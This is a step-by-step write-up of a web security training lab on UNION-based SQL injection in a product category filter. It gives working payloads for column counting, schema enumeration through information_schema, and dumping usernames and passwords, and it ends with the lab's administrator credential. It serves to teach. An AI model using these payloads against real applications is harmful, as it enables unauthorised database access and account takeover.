Lab: SQL Injection UNION Attack: Listing Database Contents (Non-Oracle)

**Description:**
This lab contains a SQL injection vulnerability in the product category filter. The results from the query are reflected in the application's response, allowing an attacker to use a UNION-based attack to extract data from other tables and enumerate the database structure. To solve the lab, enumerate the database tables and columns, extract the administrator credentials from the users table, and authenticate.

**Tools Used:**
- **BurpSuite** - For intercepting, analyzing HTTP requests, and executing query payloads.

---

### Step 1: Determine the Number of Columns

First, I used the `ORDER BY` technique to identify how many columns are returned by the original backend query.

* **Payload:**
  ```sql
  category=Pets' ORDER BY 2--
  ```

* **Execution:** Appending `' ORDER BY 2--` succeeded, but `' ORDER BY 3--` failed, confirming that the original query returns exactly **2 columns**.

![Step 1: Order BY Test](images/01-order-by-non-oracle.png)

---

### Step 2: Confirm Text-Compatible Columns

Next, I tested both columns to confirm they can accept text data.

* **Payload:**
  ```sql
  category=Pets' UNION SELECT 'abc','def'--
  ```

  **Result:** Both columns successfully returned text, indicating both columns are text-compatible and can be used to extract data.

---

### Step 3: Extract Table Names

I queried the database schema tables view (`information_schema.tables`) to list all table names and locate the target users table.

* **Payload:**
  ```sql
  category=Pets' UNION SELECT table_name,null FROM information_schema.tables--
  ```

  **Result:** The query returned all tables in the database, including the randomized users table: **`users_mkiafm`**.

![Step 3: Table Enumeration](images/02-tables1-non-oracle.jpeg)
![Step 3: Table Names Found](images/02-tables2-non-oracle.jpeg)

---

### Step 4: Extract Column Names

I queried `information_schema.columns` to discover the column names within the target `users_mkiafm` table.

* **Payload:**
  ```sql
  category=Pets' UNION SELECT column_name,null FROM information_schema.columns WHERE table_name='users_mkiafm'--
  ```

  **Result:** Enumerate returned two target columns:
  * **Username Column:** `username_lugdih`
  * **Password Column:** `password_lrnrix`

![Step 4: Column Enumeration](images/03-columns-non-oracle.jpeg)

---

### Step 5: Extract Credentials

I crafted a `UNION SELECT` query to dump all usernames and passwords from the `users_mkiafm` table using the identified column names.

* **Payload:**
  ```sql
  category=Pets' UNION SELECT username_lugdih,password_lrnrix FROM users_mkiafm--
  ```

  **Result:** The credentials of all users, including the administrator, were rendered on the screen.

![Step 5: Credentials Extracted](images/04-credentials-non-oracle.jpg)

* **Recovered Credentials:**
  * **Username:** administrator
  * **Password:** j605658e4pghy230cpe6

---

### Step 6: Authenticate

I navigated to the login page and logged in using the extracted administrator credentials.

**Result:** Successfully authenticated as the administrator, solving the lab!

![Lab Solved](images/05-solved-non-oracle.jpg)
